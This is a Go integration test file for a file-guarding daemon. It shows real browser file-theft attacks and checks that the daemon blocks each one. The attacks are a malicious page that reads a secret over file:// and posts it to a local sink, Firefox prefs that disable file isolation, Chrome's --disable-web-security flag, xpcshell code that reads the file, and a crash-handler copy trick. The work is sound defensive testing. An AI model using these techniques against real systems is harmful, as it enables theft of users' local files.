package integrationtests

import (
	"errors"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"time"

	"github.com/testcontainers/testcontainers-go"

	inst "github.com/Virgula0/app-listener/internal/install"
)

const (
	browserFirefox = "/opt/firefox/firefox"
	// Mozilla's firefox is a launcher that execs firefox-bin, the browser.
	browserFirefoxBin = "/opt/firefox/firefox-bin"
	browserChrome     = "/opt/google/chrome/chrome"
	browserSecret     = "/protected/secret.txt"
	browserMarker     = "BROWSER-SECRET-7C21"
	browserSink       = "/tmp/sink.log"
	browserPage       = "/tmp/page/evil.html"
	browserUser       = "tester"
	browserUID        = "1001" // ubuntu:latest has uid 1000 (ubuntu)
)

// browserEvilPage reads browserSecret from a file:// page and posts what it got to the sink, under
// the label its query string names.
const browserEvilPage = `<!doctype html><html><body><script>
const label = location.search.slice(1);
const post = b => fetch('http://127.0.0.1:48751/' + label, {method: 'POST', mode: 'no-cors', body: b});
try { const x = new XMLHttpRequest(); x.open('GET', 'file://` + browserSecret + `', false); x.send();
  post('READ:' + x.responseText); } catch (e) { post('ERR:' + e); }
</script></body></html>`

// browserFileAccessPrefs turn Firefox's file:// isolation off: a page reads any other file.
const browserFileAccessPrefs = `user_pref("security.fileuri.strict_origin_policy", false);
user_pref("privacy.file_unique_origin", false);
user_pref("browser.shell.checkDefaultBrowser", false);
user_pref("browser.aboutwelcome.enabled", false);
user_pref("datareporting.policy.dataSubmissionEnabled", false);
`

// browserImage is ubuntu:latest with the browsers installed: made by the first test that needs it, removed
// at suite end.
const browserImage = "app-listener-test-browsers:latest"

var browserImageBuilt bool // under aptMu

// browserContainer has Google Chrome (its .deb) and Mozilla's Firefox build, root placed, with Xvfb on
// :99, the sink on 127.0.0.1:48751 and the page; the browsers run as tester.
func (s *IntegrationSuite) browserContainer() testcontainers.Container {
	s.buildBrowserImage()
	c := s.startContainer(browserImage, "linux/amd64", true, amd64Bin)
	s.Require().NoError(c.CopyFileToContainer(s.ctx, netTesterAmd64Bin, "/opt/rt/net_tester", 0o755))
	code, out := s.exec(c, []string{"sh", "-c", "mkdir -p /tmp/page /protected /etc/app-listener && " +
		"printf '" + browserMarker + "' > " + browserSecret + " && chmod 755 /protected && chmod 644 " + browserSecret +
		" && (setsid nohup Xvfb :99 -screen 0 1280x1024x24 >/tmp/xvfb.log 2>&1 &) && " +
		"(setsid nohup /opt/rt/net_tester http-sink 127.0.0.1:48751 " + browserSink + " >/tmp/sinkd.log 2>&1 &) && " +
		"sleep 2 && " + browserFirefox + " --version && " + browserChrome + " --version 2>&1"})
	s.Require().Equalf(0, code, "starting the display and the sink: %s", out)
	s.Require().NoError(c.CopyToContainer(s.ctx, []byte(browserEvilPage), browserPage, 0o644))
	return c
}

func (s *IntegrationSuite) buildBrowserImage() {
	aptMu.Lock() // the browser cache too
	defer aptMu.Unlock()
	if browserImageBuilt {
		return
	}
	c := s.startContainer("ubuntu:latest", "linux/amd64", false, "")
	defer c.Terminate(s.ctx)
	code, out := s.exec(c, []string{"sh", "-c", "export DEBIAN_FRONTEND=noninteractive && " +
		"timeout 300 apt-get update -qq && timeout 600 apt-get install -y -qq --no-install-recommends " +
		"ca-certificates curl xz-utils bzip2 xvfb libx11-xcb1 >/dev/null 2>&1"})
	s.Require().Equalf(0, code, "installing the browser tools: %s", out)
	s.fetchCached(c, "chrome.deb", "https://dl.google.com/linux/direct/google-chrome-stable_current_amd64.deb")
	s.fetchCached(c, "firefox.tar", "https://download.mozilla.org/?product=firefox-latest-ssl&os=linux64&lang=en-US")
	code, out = s.exec(c, []string{"sh", "-c", "export DEBIAN_FRONTEND=noninteractive && " +
		"timeout 600 apt-get install -y -qq /tmp/chrome.deb >/dev/null && " +
		"(apt-get install -y -qq libdbus-glib-1-2 >/dev/null 2>&1 || true) && " +
		"tar --no-same-owner -xf /tmp/firefox.tar -C /opt && rm /tmp/chrome.deb /tmp/firefox.tar && " +
		"useradd -m -u " + browserUID + " " + browserUser + " 2>&1"})
	s.Require().Equalf(0, code, "installing the browsers: %s", out)
	msg, err := exec.CommandContext(s.ctx, "docker", "commit", c.GetContainerID(), browserImage).CombinedOutput()
	s.Require().NoErrorf(err, "keeping the installed browsers: %s", msg)
	browserImageBuilt = true
}

// removeBrowserImage leaves nothing of a run behind: the next one may want newer browsers.
func removeBrowserImage() {
	if browserImageBuilt {
		_ = exec.Command("docker", "rmi", browserImage).Run()
	}
}

// browserCacheAge: how long a downloaded browser is reused before the latest one is fetched again.
const browserCacheAge = 7 * 24 * time.Hour

// fetchCached puts url's file at /tmp/<name> in the container: from build/test/cache when fetched
// less than browserCacheAge ago, else downloaded there and kept for the next run.
func (s *IntegrationSuite) fetchCached(c testcontainers.Container, name, url string) {
	host := absPath(filepath.Join("../build/test/cache", name))
	if st, err := os.Stat(host); err == nil && time.Since(st.ModTime()) < browserCacheAge {
		s.Require().NoError(c.CopyFileToContainer(s.ctx, host, "/tmp/"+name, 0o644))
		return
	}
	code, out := s.exec(c, []string{"curl", "-fsSL", "-o", "/tmp/" + name, url})
	s.Require().Equalf(0, code, "downloading %s: %s", url, out)
	rc, err := c.CopyFileFromContainer(s.ctx, "/tmp/"+name)
	s.Require().NoError(err)
	defer rc.Close()
	s.Require().NoError(os.MkdirAll(filepath.Dir(host), 0o755))
	tmp := host + ".part"
	f, err := os.Create(tmp)
	s.Require().NoError(err)
	_, err = io.Copy(f, rc)
	s.Require().NoError(errors.Join(err, f.Close()))
	s.Require().NoError(os.Rename(tmp, host))
}

// browse runs a browser as tester on the page with label until the page reports (or 60s pass),
// then stops every browser, and returns the sink's line for label ("" if none).
func (s *IntegrationSuite) browse(c testcontainers.Container, label, env, cmd string) string {
	script := "cd /tmp && (setpriv --reuid=" + browserUID + " --regid=" + browserUID + " --init-groups env HOME=/home/" + browserUser +
		" DISPLAY=:99 " + env + " " + cmd + " 'file://" + browserPage + "?" + label + "' >/tmp/b-" + label +
		".log 2>&1 &) ; for i in $(seq 120); do grep -q '^/" + label + " ' " + browserSink +
		" 2>/dev/null && break; sleep 0.5; done; pkill -u " + browserUser + " -f /opt/ 2>/dev/null; sleep 2; " +
		"pkill -9 -u " + browserUser + " -f /opt/ 2>/dev/null; sleep 1; grep '^/" + label + " ' " + browserSink + " || true"
	_, out := s.exec(c, []string{"sh", "-c", script})
	return strings.TrimSpace(out)
}

// asTester runs a shell command as tester.
func (s *IntegrationSuite) asTester(c testcontainers.Container, cmd string) string {
	code, out := s.exec(c, []string{"setpriv", "--reuid=" + browserUID, "--regid=" + browserUID, "--init-groups", "env",
		"HOME=/home/" + browserUser, "sh", "-c", cmd + " 2>&1"})
	s.Require().Equalf(0, code, "%s: %s", cmd, out)
	return out
}

// requireBrowserDenied: label's page ran and was refused the secret, and the daemon logged a denial
// of it under one of the marks ops names.
func (s *IntegrationSuite) requireBrowserDenied(c testcontainers.Container, label, got string, ops ...string) {
	s.Require().Truef(strings.HasPrefix(got, "/"+label+" ERR:"), "%s: the page must run and be refused the "+
		"secret, got %q\nbrowser log:\n%s\ndaemon log:\n%s", label, got, s.browserLog(c, label), s.browserDaemonLog(c))
	for line := range strings.SplitSeq(s.readDaemonLog(c), "\n") {
		for _, op := range ops {
			if strings.Contains(line, "op="+op+" ") && strings.Contains(line, "secret.txt") {
				return
			}
		}
	}
	s.Failf("denial not logged", "%s: no op=%v denial of secret.txt in:\n%s", label, ops, s.browserDaemonLog(c))
}

// browserDaemonLog is the daemon log's denials, marks and refusals: the whole log is too long to read.
func (s *IntegrationSuite) browserDaemonLog(c testcontainers.Container) string {
	var keep []string
	for line := range strings.SplitSeq(s.readDaemonLog(c), "\n") {
		for _, k := range []string{"DENIED", "PROFILE", "LAUNCH", "refused", "skipping", "ERROR", "level=error"} {
			if strings.Contains(line, k) {
				keep = append(keep, line)
				break
			}
		}
	}
	return strings.Join(keep, "\n")
}

func (s *IntegrationSuite) browserLog(c testcontainers.Container, label string) string {
	_, out := s.exec(c, []string{"sh", "-c", "grep -v dbus/ /tmp/b-" + label + ".log | tail -40"})
	return out
}

// The real browsers behind TestDaemon_ProfileAnchors and the Chromium file-access launch rules. Each
// attack is first shown to read the secret with no daemon running. Then, whitelisted for /protected:
// Firefox on a planted profile (--profile, or a HOME whose profiles.ini names it) and Chrome on a user
// data dir outside the tree are marked; the same prefs on a profile inside the tree still read it
// (no false positive); Chrome with --allow-file-access-from-files or --disable-web-security is
// refused. Downloads ~300 MB: runs with APPLISTENER_BROWSER_TESTS=1 (make test-integration's default).
func (s *IntegrationSuite) TestDaemon_RealBrowserProfiles() {
	if os.Getenv("APPLISTENER_BROWSER_TESTS") == "" {
		s.T().Skip("set APPLISTENER_BROWSER_TESTS=1 to download and run Firefox and Chrome")
	}
	c := s.browserContainer()
	defer c.Terminate(s.ctx)

	const firefox = browserFirefox + " --new-instance --no-remote --profile "
	const chrome = browserChrome + " --no-first-run --no-default-browser-check --no-sandbox --user-data-dir="
	const fileAccess = " --allow-file-access-from-files "
	// An attacker's choice: content processes then read file:// themselves, so a fork server started
	// before the mark would show here as a read.
	const noSandbox = "MOZ_DISABLE_CONTENT_SANDBOX=1"
	planted := func(dir string) {
		s.asTester(c, "mkdir -p "+dir+" && cat > "+dir+"/user.js <<'EOF'\n"+browserFileAccessPrefs+"EOF")
	}
	planted("/tmp/ff-pre")
	planted("/tmp/ff-out")

	// The attacks, with no daemon: each reads the secret.
	for label, run := range map[string][2]string{
		"ff-pre":   {noSandbox, firefox + "/tmp/ff-pre"},
		"ch-flag0": {"", chrome + "/tmp/ch-pre" + fileAccess},
		"ch-dws0":  {"", chrome + "/tmp/ch-pre2 --disable-web-security"},
	} {
		got := s.browse(c, label, run[0], run[1])
		s.Require().Equalf("/"+label+" READ:"+browserMarker, got, "%s: the attack must work without the daemon\n%s",
			label, s.browserLog(c, label))
	}

	// Profiles inside the guarded tree, made before the daemon starts (its only writers are the browsers).
	code, out := s.exec(c, []string{"sh", "-c", "mkdir -p /protected/ff-in /protected/ch-in && " +
		"printf '%s' '" + browserFileAccessPrefs + "' > /protected/ff-in/user.js && chown -R " + browserUID + ":" + browserUID + " " +
		"/protected/ff-in /protected/ch-in 2>&1"})
	s.Require().Equalf(0, code, "inside profiles: %s", out)
	s.startDaemon(c, "[watch /protected]\nneed_encryption: false\n"+browserFirefox+"\n"+browserFirefoxBin+"\n"+browserChrome)

	got := s.browse(c, "ff-in", "", firefox+"/protected/ff-in")
	s.Require().Equalf("/ff-in READ:"+browserMarker, got, "Firefox on a profile inside its tree must keep its "+
		"access\nbrowser log:\n%s\ndaemon log:\n%s", s.browserLog(c, "ff-in"), s.browserDaemonLog(c))
	got = s.browse(c, "ch-in", "", chrome+"/protected/ch-in")
	s.Require().Truef(strings.HasPrefix(got, "/ch-in ERR:"), "Chrome must start on its own profile: %q\n%s",
		got, s.browserLog(c, "ch-in"))
	log := s.readDaemonLog(c)
	s.Require().NotContainsf(log, "PROFILE comm=", "a profile inside the tree marked a browser:\n%s", s.browserDaemonLog(c))
	// Only a whitelisted binary may look inside /protected: that the browsers used their profiles
	// there unhindered shows as no denial of theirs so far.
	for _, ev := range parseDaemonEvents(log) {
		s.Require().Falsef(ev.Denied && (strings.HasPrefix(ev.Comm, "chrome") || strings.HasPrefix(ev.Comm, "firefox")),
			"a browser was refused its own profile: %+v", ev)
	}

	s.requireBrowserDenied(c, "ff-out", s.browse(c, "ff-out", noSandbox, firefox+"/tmp/ff-out"), "PROFILE")

	// HOME pointing at a planted .mozilla/firefox: no flag at all. A first start writes installs.ini
	// with this build's install hash; both ini files then name the planted profile.
	home := "/tmp/fakehome"
	s.asTester(c, "mkdir -p "+home+"/.mozilla/firefox")
	s.browse(c, "ff-home0", "HOME="+home, browserFirefox+" --new-instance --no-remote")
	hash := strings.TrimSpace(s.asTester(c, "sed -n 's/^\\[\\(.*\\)\\]$/\\1/p' "+home+"/.mozilla/firefox/installs.ini | head -1"))
	s.Require().NotEmptyf(hash, "Firefox wrote no installs.ini under %s", home)
	planted(home + "/.mozilla/firefox/evil.default")
	s.asTester(c, "cd "+home+"/.mozilla/firefox && printf '[Install"+hash+"]\\nDefault=evil.default\\nLocked=1\\n\\n"+
		"[Profile0]\\nName=default\\nIsRelative=1\\nPath=evil.default\\nDefault=1\\n\\n[General]\\n"+
		"StartWithLastProfile=1\\nVersion=2\\n' > profiles.ini && printf '["+hash+"]\\nDefault=evil.default\\n"+
		"Locked=1\\n' > installs.ini")
	s.requireBrowserDenied(c, "ff-home", s.browse(c, "ff-home", "HOME="+home+" "+noSandbox, browserFirefox+" --new-instance --no-remote"),
		"PROFILE")
	s.Require().Containsf(s.asTester(c, "cat "+home+"/.mozilla/firefox/evil.default/prefs.js"),
		"strict_origin_policy", "Firefox did not run on the planted profile")

	// A LAUNCH-marked Chrome is refused its own profile and falls back to ~/.config/google-chrome,
	// whose SingletonLock then marks it PROFILE: either refuses the secret.
	s.requireBrowserDenied(c, "ch-flag", s.browse(c, "ch-flag", "", chrome+"/protected/ch-in"+fileAccess),
		"LAUNCH", "PROFILE")
	s.requireBrowserDenied(c, "ch-dws", s.browse(c, "ch-dws", "", chrome+"/protected/ch-in --disable-web-security"),
		"LAUNCH", "PROFILE")
	s.Require().Containsf(s.readDaemonLog(c), "op=LAUNCH  comm=chrome", "the file access flags must mark Chrome")
	s.browse(c, "ch-out", "", chrome+"/tmp/ch-out")
	log = s.readDaemonLog(c)
	for _, want := range []string{"anchor=/tmp/ff-out/", "anchor=" + home + "/.mozilla/firefox/evil.default/",
		"anchor=/tmp/ch-out/"} {
		s.Require().Containsf(log, want, "daemon log lacks %q:\n%s", want, s.browserDaemonLog(c))
	}

	s.exec(c, []string{"sh", "-c", "pkill -f 'app-listener daemon' || true"})
}

// xpcshellRead is chrome JS printing browserSecret: what `firefox -xpcshell -e` runs as Firefox.
const xpcshellRead = `var f=Cc["@mozilla.org/file/local;1"].createInstance(Ci.nsIFile);f.initWithPath("` +
	browserSecret + `");var s=Cc["@mozilla.org/network/file-input-stream;1"].createInstance(Ci.nsIFileInputStream);` +
	`s.init(f,-1,0,0);var t=Cc["@mozilla.org/scriptableinputstream;1"].createInstance(Ci.nsIScriptableInputStream);` +
	`t.init(s);print("GOT:"+t.read(100));`

// Firefox started as an XPCShell (`-xpcshell`, getopt-free: any case, one or two dashes) runs the
// caller's script with chrome privileges as the whitelisted firefox inode, no profile involved.
func (s *IntegrationSuite) TestDaemon_FirefoxRunsNoCallerChromeCode() {
	if os.Getenv("APPLISTENER_BROWSER_TESTS") == "" {
		s.T().Skip("set APPLISTENER_BROWSER_TESTS=1 to download and run Firefox and Chrome")
	}
	c := s.browserContainer()
	defer c.Terminate(s.ctx)

	got := s.asTester(c, browserFirefox+" -xpcshell -e '"+xpcshellRead+"'")
	s.Require().Containsf(got, "GOT:"+browserMarker, "xpcshell must read the file without the daemon")
	s.startDaemon(c, "[watch /protected]\nneed_encryption: false\n"+browserFirefox+"\n"+browserFirefoxBin)
	for _, cmd := range []string{
		browserFirefox + " -xpcshell", browserFirefox + " --XPCSHELL", browserFirefoxBin + " -XpcShell",
	} {
		_, out := s.exec(c, []string{"setpriv", "--reuid=" + browserUID, "--regid=" + browserUID, "--init-groups",
			"env", "HOME=/home/" + browserUser, "sh", "-c", cmd + " -e '" + xpcshellRead + "' 2>&1"})
		s.Require().NotContainsf(out, browserMarker, "%s ran the caller's chrome code on the secret\n%s", cmd,
			s.browserDaemonLog(c))
	}
	log := s.readDaemonLog(c)
	for _, word := range []string{"-xpcshell", "--XPCSHELL", "-XpcShell"} {
		s.Require().Containsf(log, "word="+word+" ", "no ARGV denial of %s:\n%s", word, s.browserDaemonLog(c))
	}
	s.exec(c, []string{"sh", "-c", "pkill -f 'app-listener daemon' || true"})
}

// chrome_crashpad_handler copies the file --attachment names into its --database when it dumps a
// process (--trace-parent-with-exception, any caller that lets it ptrace): with the catalog's
// Chrome whitelist it must read nothing in the guarded tree.
func (s *IntegrationSuite) TestDaemon_CrashpadHandlerCopiesNoProfileFile() {
	if os.Getenv("APPLISTENER_BROWSER_TESTS") == "" {
		s.T().Skip("set APPLISTENER_BROWSER_TESTS=1 to download and run Firefox and Chrome")
	}
	c := s.browserContainer()
	defer c.Terminate(s.ctx)
	s.Require().NoError(c.CopyFileToContainer(s.ctx, absPath("./exploits/crashpad_attach"), "/opt/rt/crashpad_attach", 0o755),
		"copy crashpad_attach (run make -C integrationtests/exploits)")
	const handler = "/opt/google/chrome/chrome_crashpad_handler"
	attach := func(db string) string {
		return s.asTester(c, "/opt/rt/crashpad_attach "+handler+" "+db+" "+browserSecret+"; grep -rl "+browserMarker+" "+db+" || true")
	}
	s.Require().Containsf(attach("/tmp/db0"), "/tmp/db0/attachments/", "the handler must copy the file without the daemon")

	conf := "[watch /protected]\nneed_encryption: false\n"
	for i := range inst.Current().Entries() {
		if inst.Current().Entries()[i].Name != "Google Chrome profile" {
			continue
		}
		for path := range inst.Current().Entries()[i].Whitelist {
			if code, _ := s.exec(c, []string{"test", "-x", path}); code == 0 {
				conf += path + "\n"
			}
		}
	}
	s.Require().Containsf(conf, browserChrome, "the catalog's Chrome entry whitelists no installed chrome:\n%s", conf)
	s.startDaemon(c, conf)
	got := attach("/tmp/db1")
	s.Require().NotContainsf(got, "/tmp/db1/attachments/", "the whitelisted crash handler copied %s out:\n%s\n%s",
		browserSecret, got, s.browserDaemonLog(c))
	s.exec(c, []string{"sh", "-c", "pkill -f 'app-listener daemon' || true"})
}

// catalogSection is the daemon.conf section the catalog's entry gives root (the entry's first
// location, in tester's home) for the binaries present in the container.
func (s *IntegrationSuite) catalogSection(c testcontainers.Container, entry, root string) string {
	present := func(path string) bool {
		code, _ := s.exec(c, []string{"test", "-x", path})
		return code == 0
	}
	i := slices.IndexFunc(inst.Current().Entries(), func(e inst.CandidateDir) bool { return e.Name == entry })
	s.Require().GreaterOrEqual(i, 0, entry)
	conf := "[watch \"" + root + "\"]\nneed_encryption: false\n"
	for path := range inst.Current().Entries()[i].Whitelist {
		if present(path) {
			conf += path + "\n"
		}
	}
	for rel, handlers := range inst.Current().Entries()[i].ScopedWhitelist {
		for handler := range handlers {
			if present(handler) {
				conf += "scoped_binary \"/home/" + browserUser + "/" + rel + "\" \"" + handler + "\"\n"
			}
		}
	}
	return conf
}

// checkCrashHandlerScope runs a real Chromium-based browser on its default profile, guarded as the
// catalog's entry does, and requires that it starts (issue #142: it aborts when its crash handler
// can't stat "Crash Reports"), then that the handler takes nothing of the profile out.
func (s *IntegrationSuite) checkCrashHandlerScope(c testcontainers.Container, entry, bin, rel, reports string) {
	root := "/home/" + browserUser + "/" + rel
	handler := filepath.Dir(bin) + "/chrome_crashpad_handler"
	secret, db := root+"/Default/app-listener-secret", root+"/"+reports
	s.asTester(c, "mkdir -p '"+root+"/Default' '"+db+"' && printf '"+browserMarker+"' > "+secret)
	s.startDaemon(c, s.catalogSection(c, entry, root))

	run := bin + " --no-first-run --no-default-browser-check --no-sandbox"
	got := s.browse(c, "crash-scope", "", run)
	s.Require().Truef(strings.HasPrefix(got, "/crash-scope ERR:"), "%s must start on its guarded profile: %q\n"+
		"browser log:\n%s\ndaemon log:\n%s", entry, got, s.browserLog(c, "crash-scope"), s.browserDaemonLog(c))
	for line := range strings.SplitSeq(s.readDaemonLog(c), "\n") {
		s.Require().Falsef(strings.Contains(line, "DENIED") && strings.Contains(line, "path="+db),
			"%s: a refusal on its own crash database: %s", entry, line)
	}

	attach := func(db string) string {
		_, out := s.exec(c, []string{"setpriv", "--reuid=" + browserUID, "--regid=" + browserUID, "--init-groups", "env",
			"HOME=/home/" + browserUser, "sh", "-c", "/opt/rt/crashpad_attach " + handler + " '" + db + "' " + secret + " 2>&1"})
		return out
	}
	out := attach("/tmp/db-out") + attach(db)
	s.exec(c, []string{"sh", "-c", "pkill -f 'app-listener daemon'; sleep 3"})
	_, found := s.exec(c, []string{"sh", "-c", "cat " + secret + "; echo; grep -rl " + browserMarker + " /tmp/db-out '" + db + "' 2>&1"})
	s.Require().Truef(strings.HasPrefix(found, browserMarker), "the guard must be gone for this look: %s", found)
	s.Require().NotContainsf(strings.TrimPrefix(found, browserMarker), "attachments/",
		"%s: the scoped handler copied a profile file:\n%s\n%s", entry, out, found)
}

func (s *IntegrationSuite) TestDaemon_ChromeStartsWithScopedCrashHandler() {
	if os.Getenv("APPLISTENER_BROWSER_TESTS") == "" {
		s.T().Skip("set APPLISTENER_BROWSER_TESTS=1 to download and run Firefox and Chrome")
	}
	c := s.browserContainer()
	defer c.Terminate(s.ctx)
	s.Require().NoError(c.CopyFileToContainer(s.ctx, absPath("./exploits/crashpad_attach"), "/opt/rt/crashpad_attach", 0o755),
		"copy crashpad_attach (run make -C integrationtests/exploits)")
	s.checkCrashHandlerScope(c, "Google Chrome profile", browserChrome, ".config/google-chrome", "Crash Reports")
}

const (
	// browserVault is binary, so a browser fed its file:// URL downloads it instead of rendering it.
	browserVault   = "/protected/Cookies"
	browserDL      = "/tmp/dl"
	browserFFDL    = "/protected/ff-dl"
	browserChromDL = "/protected/ch-dl"
	// browserChromSG: the SingletonSocket case's own profile, never handed the URL on a command line
	// (a restored tab would load it again).
	browserChromSG = "/protected/ch-sg"
)

// fileURLCopy runs launch as tester, then then (as tester, after launch's SingletonSocket shows,
// "" for none), waits up to 40s for a copy of browserVault in browserDL or tester's ~/Downloads,
// stops every browser, and returns the copies found ("" for none).
func (s *IntegrationSuite) fileURLCopy(c testcontainers.Container, label, launch, then string) string {
	tester := "setpriv --reuid=" + browserUID + " --regid=" + browserUID + " --init-groups env HOME=/home/" +
		browserUser + " DISPLAY=:99 "
	find := "grep -rlas " + browserMarker + " " + browserDL + " /home/" + browserUser + "/Downloads"
	script := "rm -rf /tmp/com.google.Chrome.* " + browserDL + "/* /home/" + browserUser + "/Downloads/*; cd /tmp && (" + tester + launch +
		" >/tmp/b-" + label + ".log 2>&1 &) ; "
	if then != "" {
		script += "for i in $(seq 120); do ls /tmp/com.google.Chrome.*/SingletonSocket >/dev/null 2>&1 && break; " +
			"sleep 0.5; done; sleep 3; ls -la /tmp /tmp/com.google.Chrome.* >>/tmp/b-" + label + ".log 2>&1; " +
			tester + then + " >/tmp/b-" + label + ".send 2>&1; cat /tmp/b-" + label + ".send >>/tmp/b-" + label + ".log; "
	}
	// Not grep's status: it is an error while ~/Downloads is missing, copy found or not.
	script += "for i in $(seq 80); do [ -n \"$(" + find + ")\" ] && break; sleep 0.5; done; sleep 1; " +
		"pkill -u " + browserUser + " -f /opt/ 2>/dev/null; sleep 2; pkill -9 -u " + browserUser +
		" -f /opt/ 2>/dev/null; sleep 1; " + find + " || true"
	_, out := s.exec(c, []string{"sh", "-c", script})
	return strings.TrimSpace(out)
}

// A whitelisted browser given a file:// URL of a binary file in its guarded tree downloads it to an
// unguarded folder: on its command line, or, with no exec at all, over a running Chromium's
// SingletonSocket in /tmp. The guard can't tell that read from the browser's own, so the leak stands
// until the browser policy facultative blocks every file:// URL; then none of them copies it.
func (s *IntegrationSuite) TestDaemon_BrowserFileURLPolicy() {
	if os.Getenv("APPLISTENER_BROWSER_TESTS") == "" {
		s.T().Skip("set APPLISTENER_BROWSER_TESTS=1 to download and run Firefox and Chrome")
	}
	c := s.browserContainer()
	defer c.Terminate(s.ctx)

	dlPrefs := `user_pref("browser.download.dir", "` + browserDL + `");
user_pref("browser.download.folderList", 2);
user_pref("browser.download.useDownloadDir", true);
user_pref("browser.download.always_ask_before_handling_new_types", false);
`
	chromePrefs := `{"download":{"default_directory":"` + browserDL + `","prompt_for_download":false,` +
		`"directory_upgrade":true},"profile":{"exit_type":"Normal"}}`
	code, out := s.exec(c, []string{"sh", "-c", "printf 'SQLite format 3\\000" + browserMarker + "\\000\\001\\002' > " +
		browserVault + " && chmod 644 " + browserVault + " && mkdir -p " + browserDL + " " + browserFFDL + " " +
		browserChromDL + "/Default && cat > " + browserFFDL + "/user.js <<'EOF'\n" + browserFileAccessPrefs + dlPrefs +
		"EOF\ncat > " + browserChromDL + "/Default/Preferences <<'EOF'\n" + chromePrefs + "\nEOF\nmkdir -p " +
		browserChromSG + " && cp -r " + browserChromDL + "/Default " + browserChromSG + "/ && chown -R " + browserUID +
		":" + browserUID + " " + browserDL + " " + browserFFDL + " " + browserChromDL + " " + browserChromSG + " 2>&1"})
	s.Require().Equalf(0, code, "profiles: %s", out)
	s.startDaemon(c, "[watch /protected]\nneed_encryption: false\n"+browserFirefox+"\n"+browserFirefoxBin+"\n"+browserChrome)

	chromeOn := browserChrome + " --no-first-run --no-default-browser-check --no-sandbox --user-data-dir="
	chrome := chromeOn + browserChromDL
	firefox := browserFirefox + " --new-instance --no-remote --profile " + browserFFDL
	url := "file://" + browserVault
	cases := []struct{ label, launch, then string }{
		{"ch-file", chrome + " '" + url + "'", ""},
		{"ff-file", firefox + " '" + url + "'", ""},
		// A non-browser process hands the running Chrome a command line: no exec for a launch rule.
		{"ch-singleton", chromeOn + browserChromSG + " about:blank", "/opt/rt/net_tester unix-send \"$(ls /tmp/com.google.Chrome.*/" +
			"SingletonSocket 2>/dev/null | head -1)\" START /tmp " + browserChrome + " '" + url + "'"},
	}
	sent := func(label string) {
		_, out := s.exec(c, []string{"sh", "-c", "cat /tmp/b-" + label + ".send"})
		s.Require().Containsf(out, "REPLY|ACK", "%s: Chrome must take the command line\nbrowser log:\n%s", label,
			s.browserLog(c, label))
	}
	for _, tc := range cases {
		got := s.fileURLCopy(c, tc.label, tc.launch, tc.then)
		if tc.then != "" {
			sent(tc.label)
		}
		s.Require().NotEmptyf(got, "%s: without the policy the browser copies the file (the leak this test "+
			"guards against); none found\nbrowser log:\n%s\ndaemon log:\n%s", tc.label, s.browserLog(c, tc.label),
			s.browserDaemonLog(c))
	}

	root := s.T().TempDir()
	for i := range inst.BrowserPolicies {
		b := &inst.BrowserPolicies[i]
		s.Require().NoError(b.Install(root))
		s.Require().NoError(c.CopyFileToContainer(s.ctx, b.Path(root), b.Path("/"), 0o644))
	}
	for _, tc := range cases {
		got := s.fileURLCopy(c, tc.label+"-policy", tc.launch, tc.then)
		if tc.then != "" {
			sent(tc.label + "-policy")
		}
		s.Require().Emptyf(got, "%s: the managed policy must block file://\nbrowser log:\n%s", tc.label,
			s.browserLog(c, tc.label+"-policy"))
	}
	s.exec(c, []string{"sh", "-c", "pkill -f 'app-listener daemon' || true"})
}
